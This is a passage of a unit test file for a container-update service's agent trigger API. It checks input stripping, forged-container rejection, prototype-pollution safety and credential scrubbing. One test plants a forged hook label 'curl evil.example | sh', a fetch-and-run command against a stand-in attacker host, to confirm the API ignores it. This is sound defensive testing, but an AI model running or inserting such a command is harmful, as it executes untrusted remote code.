import { afterEach, beforeEach, describe, expect, test } from 'vitest';
import { mapComponentsToList } from '../../api/component.js';
import * as apiTrigger from '../../api/trigger.js';
import * as registry from '../../registry/index.js';
import * as storeContainer from '../../store/container.js';
import type { Database } from '../../store/db/driver.js';
import * as updateOperationStore from '../../store/update-operation.js';
import { createMigratedMemoryDatabase } from '../../test/sqlite-db.js';
import { UpdateRequestError } from '../../updates/request-update.js';
import * as triggerApi from './trigger.js';

const { mockLoggerChild, mockLogError, mockLogWarn } = vi.hoisted(() => ({
  mockLoggerChild: vi.fn(),
  mockLogError: vi.fn(),
  mockLogWarn: vi.fn(),
}));

vi.mock('../../log/index.js', () => ({
  default: {
    child: mockLoggerChild.mockReturnValue({
      info: vi.fn(),
      warn: mockLogWarn,
      error: mockLogError,
      debug: vi.fn(),
    }),
  },
}));

vi.mock('../../registry/index.js', () => ({
  getState: vi.fn(),
}));

vi.mock('../../store/container.js', () => ({
  getContainer: vi.fn(),
}));

vi.mock('../../api/trigger.js', () => ({
  runTriggerFromController: vi.fn(),
}));

vi.mock('../../api/component.js', () => ({
  mapComponentsToList: vi.fn().mockReturnValue([]),
}));

describe('agent API trigger', () => {
  let req;
  let res;

  beforeEach(() => {
    vi.clearAllMocks();
    req = { params: {}, body: {} };
    storeContainer.getContainer.mockImplementation((id) => ({ id, labels: {} }));
    res = {
      json: vi.fn(),
      status: vi.fn().mockReturnThis(),
    };
  });

  describe('getTriggers', () => {
    test('should return list of triggers', () => {
      const triggers = { 'docker.update': {} };
      registry.getState.mockReturnValue({ trigger: triggers });
      triggerApi.getTriggers(req, res);
      expect(mapComponentsToList).toHaveBeenCalledWith(triggers, 'trigger');
      expect(res.json).toHaveBeenCalled();
    });
  });

  describe('runTrigger', () => {
    test('should strip agent field from body and delegate to api trigger', async () => {
      req.body = { id: 'c1', agent: 'remote-agent' };
      await triggerApi.runTrigger(req, res);
      expect(req.body.agent).toBeUndefined();
      expect(apiTrigger.runTriggerFromController).toHaveBeenCalledWith(req, res);
    });

    test('should handle body without agent field', async () => {
      req.body = { id: 'c1' };
      await triggerApi.runTrigger(req, res);
      expect(apiTrigger.runTriggerFromController).toHaveBeenCalledWith(req, res);
    });

    test('should handle null body', async () => {
      req.body = null;
      await triggerApi.runTrigger(req, res);
      expect(apiTrigger.runTriggerFromController).toHaveBeenCalledWith(req, res);
    });

    describe('maturity admission', () => {
      const ADMITTED = `sha256:${'a'.repeat(64)}`;

      test('moves a valid admission out of the body and onto the response locals', async () => {
        req.body = { id: 'c1', maturityAdmission: { digest: ADMITTED, extra: 'x' } };
        res.locals = {};
        await triggerApi.runTrigger(req, res);
        expect(req.body.maturityAdmission).toBeUndefined();
        expect(res.locals.maturityAdmission).toStrictEqual({ digest: ADMITTED });
        expect(apiTrigger.runTriggerFromController).toHaveBeenCalledWith(req, res);
      });

      test('creates the locals when the response has none', async () => {
        req.body = { id: 'c1', maturityAdmission: { digest: ADMITTED } };
        await triggerApi.runTrigger(req, res);
        expect(res.locals.maturityAdmission).toStrictEqual({ digest: ADMITTED });
      });

      test('drops a malformed admission instead of forwarding it', async () => {
        req.body = { id: 'c1', maturityAdmission: { digest: 'latest' } };
        res.locals = {};
        await triggerApi.runTrigger(req, res);
        expect(req.body.maturityAdmission).toBeUndefined();
        expect(res.locals.maturityAdmission).toBeUndefined();
        expect(Object.keys(res.locals)).not.toContain('maturityAdmission');
      });
    });

    describe('dispatched digest', () => {
      const DISPATCHED = `sha256:${'a'.repeat(64)}`;
      const DISPATCHED_INDEX = `sha256:${'c'.repeat(64)}`;

      test('moves a valid digest out of the body and onto the response locals', async () => {
        req.body = {
          id: 'c1',
          dispatchedDigest: { digest: DISPATCHED, indexDigest: DISPATCHED_INDEX, extra: 'x' },
        };
        res.locals = {};
        await triggerApi.runTrigger(req, res);
        expect(req.body.dispatchedDigest).toBeUndefined();
        expect(res.locals.dispatchedDigest).toStrictEqual({
          digest: DISPATCHED,
          indexDigest: DISPATCHED_INDEX,
        });
        expect(apiTrigger.runTriggerFromController).toHaveBeenCalledWith(req, res);
      });

      test('creates the locals when the response has none', async () => {
        req.body = { id: 'c1', dispatchedDigest: { digest: DISPATCHED } };
        await triggerApi.runTrigger(req, res);
        expect(res.locals.dispatchedDigest).toStrictEqual({ digest: DISPATCHED });
      });

      test('drops a malformed digest instead of forwarding it', async () => {
        req.body = { id: 'c1', dispatchedDigest: { digest: 'latest' } };
        res.locals = {};
        await triggerApi.runTrigger(req, res);
        expect(req.body.dispatchedDigest).toBeUndefined();
        expect(Object.keys(res.locals)).not.toContain('dispatchedDigest');
      });

      test('an older controller sends none and nothing is attached', async () => {
        req.body = { id: 'c1' };
        res.locals = {};
        await triggerApi.runTrigger(req, res);
        expect(Object.keys(res.locals)).not.toContain('dispatchedDigest');
      });
    });
  });

  describe('runTriggerBatch', () => {
    test('should return 400 when body is not an array', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = { not: 'array' };
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith(expect.objectContaining({ error: expect.any(String) }));
    });

    test('should return 404 when trigger is not found', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      registry.getState.mockReturnValue({ trigger: {} });
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(404);
    });

    const stored = (id: string) => ({ id, labels: {} });
    const mockTriggerWith = () => {
      const mockTrigger = { triggerBatch: vi.fn().mockResolvedValue(undefined) };
      registry.getState.mockReturnValue({ trigger: { 'docker.update': mockTrigger } });
      return mockTrigger;
    };

    test('should run the batch on the stored containers and ignore body fields', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1', agent: 'remote' }, { id: 'c2' }];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
        [stored('c1'), stored('c2')],
        undefined,
        true,
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should ignore body labels and hand the trigger the stored container', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1', labels: { 'dd.hook.pre': 'curl evil.example | sh' } }];
      const storedC1 = { id: 'c1', labels: { 'dd.watch': 'true' } };
      storeContainer.getContainer.mockReturnValue(storedC1);
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(storeContainer.getContainer).toHaveBeenCalledWith('c1');
      const passed = mockTrigger.triggerBatch.mock.calls[0][0];
      expect(passed[0]).toBe(storedC1);
      expect(passed[0].labels['dd.hook.pre']).toBeUndefined();
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test.each(['githubdispatch', 'gitlabpipeline'])(
      'should hand a %s batch the stored container, never a forged image',
      async (type) => {
        req.params = { type, name: 'ci' };
        req.body = [{ id: 'c1', image: { name: 'attacker/evil' }, result: { tag: 'pwned' } }];
        const storedC1 = { id: 'c1', image: { name: 'library/nginx' } };
        storeContainer.getContainer.mockReturnValue(storedC1);
        const mockTrigger = { triggerBatch: vi.fn().mockResolvedValue(undefined) };
        registry.getState.mockReturnValue({ trigger: { [`${type}.ci`]: mockTrigger } });
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch.mock.calls[0][0][0]).toBe(storedC1);
        expect(res.status).toHaveBeenCalledWith(200);
      },
    );

    describe('maturity admission', () => {
      const ADMITTED = `sha256:${'a'.repeat(64)}`;

      test('attaches the body admission to a copy of the stored container', async () => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [{ id: 'c1', maturityAdmission: { digest: ADMITTED } }, { id: 'c2' }];
        const storedC1 = { id: 'c1', labels: {} };
        const storedC2 = { id: 'c2', labels: {} };
        storeContainer.getContainer.mockImplementation((id) => (id === 'c1' ? storedC1 : storedC2));
        const mockTrigger = mockTriggerWith();
        await triggerApi.runTriggerBatch(req, res);
        const passed = mockTrigger.triggerBatch.mock.calls[0][0];
        expect(passed[0]).toStrictEqual({ ...storedC1, maturityAdmission: { digest: ADMITTED } });
        expect(passed[0]).not.toBe(storedC1);
        expect(storedC1).not.toHaveProperty('maturityAdmission');
        expect(passed[1]).toBe(storedC2);
      });

      test('ignores a malformed admission', async () => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [{ id: 'c1', maturityAdmission: { digest: 'latest' } }];
        const storedC1 = { id: 'c1', labels: {} };
        storeContainer.getContainer.mockReturnValue(storedC1);
        const mockTrigger = mockTriggerWith();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch.mock.calls[0][0][0]).toBe(storedC1);
      });
    });

    describe('dispatched digest', () => {
      const DISPATCHED = `sha256:${'a'.repeat(64)}`;
      const ADMITTED = `sha256:${'b'.repeat(64)}`;

      test('attaches the body digest to a copy of the stored container', async () => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [{ id: 'c1', dispatchedDigest: { digest: DISPATCHED } }, { id: 'c2' }];
        const storedC1 = { id: 'c1', labels: {} };
        const storedC2 = { id: 'c2', labels: {} };
        storeContainer.getContainer.mockImplementation((id) => (id === 'c1' ? storedC1 : storedC2));
        const mockTrigger = mockTriggerWith();
        await triggerApi.runTriggerBatch(req, res);
        const passed = mockTrigger.triggerBatch.mock.calls[0][0];
        expect(passed[0]).toStrictEqual({ ...storedC1, dispatchedDigest: { digest: DISPATCHED } });
        expect(passed[0]).not.toBe(storedC1);
        expect(storedC1).not.toHaveProperty('dispatchedDigest');
        expect(passed[1]).toBe(storedC2);
      });

      test('attaches the digest next to a maturity admission', async () => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [
          {
            id: 'c1',
            maturityAdmission: { digest: ADMITTED },
            dispatchedDigest: { digest: DISPATCHED },
          },
        ];
        const storedC1 = { id: 'c1', labels: {} };
        storeContainer.getContainer.mockReturnValue(storedC1);
        const mockTrigger = mockTriggerWith();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch.mock.calls[0][0][0]).toStrictEqual({
          ...storedC1,
          maturityAdmission: { digest: ADMITTED },
          dispatchedDigest: { digest: DISPATCHED },
        });
      });

      test('ignores a malformed digest', async () => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [{ id: 'c1', dispatchedDigest: { digest: 'latest' } }];
        const storedC1 = { id: 'c1', labels: {} };
        storeContainer.getContainer.mockReturnValue(storedC1);
        const mockTrigger = mockTriggerWith();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch.mock.calls[0][0][0]).toBe(storedC1);
      });
    });

    test('should return 404 and run nothing when any id is unknown', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }, { id: 'ghost' }, { id: 42 }];
      storeContainer.getContainer.mockImplementation((id) =>
        id === 'ghost' ? undefined : stored(id),
      );
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(404);
      expect(mockLogWarn).toHaveBeenCalledWith(
        'Batch trigger docker.update names unknown containers (ghost,42)',
      );
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Container not found' }),
      );
      expect(mockTrigger.triggerBatch).not.toHaveBeenCalled();
    });

    test('should return 404 for entries that are not objects with a usable id', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [null, { id: '' }];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(404);
      expect(storeContainer.getContainer).not.toHaveBeenCalled();
      expect(mockTrigger.triggerBatch).not.toHaveBeenCalled();
    });

    describe('notification triggers', () => {
      const mockSlack = () => {
        const mockTrigger = { triggerBatch: vi.fn().mockResolvedValue(undefined) };
        registry.getState.mockReturnValue({ trigger: { 'slack.ops': mockTrigger } });
        return mockTrigger;
      };

      beforeEach(() => {
        req.params = { type: 'slack', name: 'ops' };
      });

      test('should pass body containers as sent, keeping transient fields, and strip agent', async () => {
        const notificationEvent = { kind: 'update-failed', error: 'boom' };
        req.body = [
          { id: 'c1', agent: 'remote', notificationEvent, labels: { a: 'b' } },
          { id: 'c2', name: 'nginx' },
        ];
        const mockTrigger = mockSlack();
        await triggerApi.runTriggerBatch(req, res);
        expect(storeContainer.getContainer).not.toHaveBeenCalled();
        expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
          [
            { id: 'c1', notificationEvent, labels: { a: 'b' } },
            { id: 'c2', name: 'nginx' },
          ],
          undefined,
        );
        expect(res.status).toHaveBeenCalledWith(200);
      });

      test('should deliver containers the agent store lacks', async () => {
        storeContainer.getContainer.mockReturnValue(undefined);
        req.body = [{ id: 'pruned', name: 'gone' }];
        const mockTrigger = mockSlack();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
          [{ id: 'pruned', name: 'gone' }],
          undefined,
        );
        expect(res.status).toHaveBeenCalledWith(200);
      });

      test('should deliver security digest summary rows without ids', async () => {
        const rows = [{ name: 'summary', security: { critical: 2 } }];
        req.body = rows;
        const mockTrigger = mockSlack();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(rows, undefined);
        expect(res.status).toHaveBeenCalledWith(200);
      });

      test('should map operationIds from valid ids only and strip the field', async () => {
        req.body = [
          { id: 42, operationId: 'op-numeric-id' },
          { id: '', operationId: 'op-empty-id' },
          { id: 'c-good', operationId: 'op-good' },
          { id: 'c-empty', operationId: '' },
        ];
        const mockTrigger = mockSlack();
        await triggerApi.runTriggerBatch(req, res);
        expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
          [
            { id: 42, operationId: 'op-numeric-id' },
            { id: '', operationId: 'op-empty-id' },
            { id: 'c-good' },
            { id: 'c-empty', operationId: '' },
          ],
          { operationIds: new Map([['c-good', 'op-good']]) },
        );
        expect(res.status).toHaveBeenCalledWith(200);
      });
    });

    test('rejects a batch that assigns one update id to two containers', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: 'shared' },
        { id: 'c2', operationId: 'shared' },
      ];
      const trigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(409);
      expect(trigger.triggerBatch).not.toHaveBeenCalled();
    });

    test('accepts one copy of an identical container and operation in a batch', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: 'same' },
        { id: 'c1', operationId: 'same' },
      ];
      const trigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(200);
      expect(trigger.triggerBatch).toHaveBeenCalledWith(
        [stored('c1')],
        {
          operationIds: new Map([['c1', 'same']]),
        },
        true,
      );
    });

    test('rejects two different operation ids for a container in the same batch', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: 'first' },
        { id: 'c1', operationId: 'second' },
      ];
      const trigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(409);
      expect(trigger.triggerBatch).not.toHaveBeenCalled();
    });

    test('reserves a fresh batch id before dispatch and returns the skipped row on retry', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: 'fresh' },
        { id: 'c2', operationId: 'retained' },
      ];
      const trigger = mockTriggerWith();
      const retained = { id: 'retained', containerId: 'c2', status: 'succeeded' };
      let fresh: Record<string, unknown> | undefined;
      const lookup = vi
        .spyOn(updateOperationStore, 'getOperationById')
        .mockImplementation((id) => (id === 'retained' ? retained : fresh) as never);
      const insert = vi.spyOn(updateOperationStore, 'insertOperation').mockImplementation((row) => {
        fresh = { ...row };
        return fresh as never;
      });
      const terminal = vi
        .spyOn(updateOperationStore, 'markOperationTerminal')
        .mockImplementation((_id, patch) => {
          fresh = { ...fresh, ...patch };
          return fresh as never;
        });
      const retry = { json: vi.fn(), status: vi.fn().mockReturnThis() };
      trigger.triggerBatch.mockImplementation(async () => {
        expect(fresh).toMatchObject({ id: 'fresh', status: 'queued', containerId: 'c1' });
        await triggerApi.runTriggerBatch({ ...req, body: [req.body[0]] }, retry);
        return [];
      });
      try {
        await triggerApi.runTriggerBatch(req, res);
        expect(trigger.triggerBatch).toHaveBeenCalledOnce();
        expect(retry.json).toHaveBeenCalledWith({
          operations: [expect.objectContaining({ operationId: 'fresh', status: 'queued' })],
        });
        expect(res.json).toHaveBeenCalledWith({
          operations: [expect.objectContaining({ operationId: 'retained', status: 'succeeded' })],
        });
        expect(terminal).toHaveBeenCalledWith(
          'fresh',
          expect.objectContaining({ status: 'failed' }),
        );
      } finally {
        lookup.mockRestore();
        insert.mockRestore();
        terminal.mockRestore();
      }
    });

    test('returns the stored operation on an agent batch retry after the container is gone', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1', operationId: 'finished' }];
      const trigger = mockTriggerWith();
      vi.mocked(storeContainer.getContainer).mockReturnValue(undefined);
      const lookup = vi.spyOn(updateOperationStore, 'getOperationById').mockReturnValue({
        id: 'finished',
        containerId: 'c1',
        containerName: 'web',
        status: 'succeeded',
        phase: 'succeeded',
      } as never);
      try {
        await triggerApi.runTriggerBatch(req, res);
        expect(res.status).toHaveBeenCalledWith(200);
        expect(res.json).toHaveBeenCalledWith({
          operations: [expect.objectContaining({ operationId: 'finished', status: 'succeeded' })],
        });
        expect(trigger.triggerBatch).not.toHaveBeenCalled();
      } finally {
        lookup.mockRestore();
      }
    });

    test.each(['queued', 'in-progress'])(
      'refuses a batch update while a %s operation holds the container',
      async (status) => {
        req.params = { type: 'docker', name: 'update' };
        req.body = [{ id: 'c1', operationId: 'another' }];
        const trigger = mockTriggerWith();
        const lookup = vi
          .spyOn(updateOperationStore, 'getActiveOperationByContainerId')
          .mockReturnValue({ id: 'recovering', status } as never);
        try {
          await triggerApi.runTriggerBatch(req, res);
          expect(res.status).toHaveBeenCalledWith(409);
          expect(res.json).toHaveBeenCalledWith(
            expect.objectContaining({
              error: `Container update already ${status === 'queued' ? 'queued' : 'in progress'}`,
            }),
          );
          expect(trigger.triggerBatch).not.toHaveBeenCalled();
        } finally {
          lookup.mockRestore();
        }
      },
    );

    test('should extract operationId fields and pass as runtimeContext (#289)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: 'op-uuid-1', agent: 'remote' },
        { id: 'c2', operationId: 'op-uuid-2' },
      ];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
        [stored('c1'), stored('c2')],
        {
          operationIds: new Map([
            ['c1', 'op-uuid-1'],
            ['c2', 'op-uuid-2'],
          ]),
        },
        true,
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should pass undefined runtimeContext when no container has operationId (#289)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }, { id: 'c2' }];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
        [stored('c1'), stored('c2')],
        undefined,
        true,
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should ignore empty-string operationId and not include in runtimeContext (#289)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: 'c1', operationId: '' },
        { id: 'c2', operationId: 'op-uuid-2' },
      ];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      expect(mockTrigger.triggerBatch).toHaveBeenCalledWith(
        [stored('c1'), stored('c2')],
        {
          operationIds: new Map([['c2', 'op-uuid-2']]),
        },
        true,
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should not pollute the prototype chain when container.id is __proto__/constructor/prototype (#289 / CodeQL js/remote-property-injection)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [
        { id: '__proto__', operationId: 'op-evil-1' },
        { id: 'constructor', operationId: 'op-evil-2' },
        { id: 'prototype', operationId: 'op-evil-3' },
        { id: 'c-safe', operationId: 'op-safe' },
      ];
      const mockTrigger = mockTriggerWith();
      await triggerApi.runTriggerBatch(req, res);
      const call = mockTrigger.triggerBatch.mock.calls[0];
      const operationIds = call[1].operationIds as Map<string, string>;
      expect(operationIds).toBeInstanceOf(Map);
      expect(operationIds.get('__proto__')).toBe('op-evil-1');
      expect(operationIds.get('constructor')).toBe('op-evil-2');
      expect(operationIds.get('prototype')).toBe('op-evil-3');
      expect(operationIds.get('c-safe')).toBe('op-safe');
      expect(({} as Record<string, unknown>).constructor).toBe(Object);
      expect((Object.prototype as Record<string, unknown>).polluted).toBeUndefined();
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should return 500 when trigger throws', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(new Error('trigger failed')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });
      await triggerApi.runTriggerBatch(req, res);
      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Error when running batch trigger docker.update' }),
      );
    });

    test('should return default 500 message when trigger throws non-object error', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(42),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Internal Server Error' }),
      );
    });

    test('should include trigger type and name in 500 error response when message available', async () => {
      req.params = { type: 'slack', name: 'myslack' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(new Error('trigger failed hard')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.myslack': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({
          error: expect.stringContaining('slack.myslack'),
        }),
      );
    });

    test('should include error details reason when trigger throws Error with message', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(new Error('detailed-reason')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({
          details: expect.objectContaining({ reason: 'detailed-reason' }),
        }),
      );
    });

    test('should log error with sanitized name and message when trigger throws', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(new Error('specific-fail-message')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      // Kill 82:82 LogicalOperator mutant: errorMessage='specific-fail-message'
      // ?? '' → 'specific-fail-message', && '' → '' (empty string)
      expect(mockLogError).toHaveBeenCalledWith(expect.stringContaining('specific-fail-message'));
    });

    test('should log empty string for undefined error message when non-object thrown', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(42),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      // When errorMessage is undefined, we use '' in the log
      expect(mockLogError).toHaveBeenCalledWith(expect.stringContaining(''));
    });

    test('should return 200 with empty object on success', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(200);
      expect(res.json).toHaveBeenCalledWith({});
    });

    test('should include exact error message when body is not array', async () => {
      // Kill 58:33 StringLiteral mutant
      req.params = { type: 'docker', name: 'update' };
      req.body = 'not-array';
      await triggerApi.runTriggerBatch(req, res);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Body must be an array of containers' }),
      );
    });

    test('should include trigger name in 404 error message', async () => {
      // Kill 66:33 StringLiteral mutant `` template literal
      req.params = { type: 'docker', name: 'notfound' };
      req.body = [{ id: 'c1' }];
      registry.getState.mockReturnValue({ trigger: {} });
      await triggerApi.runTriggerBatch(req, res);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Trigger notfound not found' }),
      );
    });

    test('should log empty string when errorMessage is undefined (not Stryker was here)', async () => {
      // Kill 82:98 StringLiteral "Stryker was here!" and 82:82 LogicalOperator mutants
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(42), // non-object, no message
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      // errorMessage is undefined → ?? '' → log contains ''
      // If mutant applies: ?? "Stryker was here!" → log contains 'Stryker was here!'
      // If && mutant: undefined && '' = undefined → log contains 'undefined' string
      const logCall = mockLogError.mock.calls[0][0];
      expect(logCall).not.toContain('Stryker was here!');
      expect(logCall).not.toContain('undefined');
      // Should end with ':' + ' ' + '' (empty)
      expect(logCall).toMatch(/update:?\s*$/u);
    });

    test('should include reason in error details when Error thrown', async () => {
      // Kill 87:18 ObjectLiteral {} mutant
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(new Error('specific-reason')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      const jsonCall = res.json.mock.calls[0][0];
      expect(jsonCall.details).toBeDefined();
      expect(jsonCall.details.reason).toBe('specific-reason');
    });

    test('should scrub credentials embedded in the thrown error message before sending to the client', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi
          .fn()
          .mockRejectedValue(
            new Error(
              'Webhook call failed: Authorization: Bearer sk-secret-abc123, POST https://user:hunter2@hooks.example.com/notify timed out',
            ),
          ),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      const responseBody = JSON.stringify(res.json.mock.calls[0][0]);
      expect(responseBody).not.toContain('sk-secret-abc123');
      expect(responseBody).not.toContain('hunter2');
    });

    test('triggerId is constructed from type.name (lowercased is not forced here)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      registry.getState.mockReturnValue({ trigger: {} });

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Trigger update not found' }),
      );
    });
  });

  describe('getErrorMessage', () => {
    test('should return undefined when trigger throws non-object error (no error message path)', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue(null),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      // null has no message, so getErrorMessage returns undefined → default 500
      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Internal Server Error' }),
      );
    });

    test('should return undefined when thrown object has non-string message', async () => {
      req.params = { type: 'docker', name: 'update' };
      req.body = [{ id: 'c1' }];
      const mockTrigger = {
        triggerBatch: vi.fn().mockRejectedValue({ message: 42 }),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      await triggerApi.runTriggerBatch(req, res);

      // { message: 42 } – message is not a string, getErrorMessage returns undefined
      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Internal Server Error' }),
      );
    });
  });

  describe('persisted batch reservations', () => {
    const container = (id: string) => ({ id, name: id, watcher: 'local', labels: {} });
    let database: Database;
    let triggerBatch: ReturnType<typeof vi.fn>;

    beforeEach(() => {
      database = createMigratedMemoryDatabase();
      updateOperationStore.createCollections(database, { agent: true });
      storeContainer.getContainer.mockImplementation(container);
      req.params = { type: 'docker', name: 'update' };
      triggerBatch = vi.fn();
      registry.getState.mockReturnValue({ trigger: { 'docker.update': { triggerBatch } } });
    });

    afterEach(() => database.close());

    function addBlockingOperation(status: 'queued' | 'in-progress') {
      return updateOperationStore.insertOperation({
        id: 'blocking-operation',
        containerId: 'busy',
        containerName: 'busy',
        status,
      });
    }

    test.each([Error, UpdateRequestError])(
      'fails only reservations still queued when the provider rejects with %p',
      async (ErrorType) => {
        req.body = [
          { id: 'waiting', operationId: 'waiting-operation' },
          { id: 'started', operationId: 'started-operation' },
          { id: 'finished', operationId: 'finished-operation' },
        ];
        const message = 'Could not read https://user:secret@compose.example.com/compose.yml';
        const error =
          ErrorType === UpdateRequestError
            ? new UpdateRequestError(422, message)
            : new Error(message);
        triggerBatch.mockImplementation(async () => {
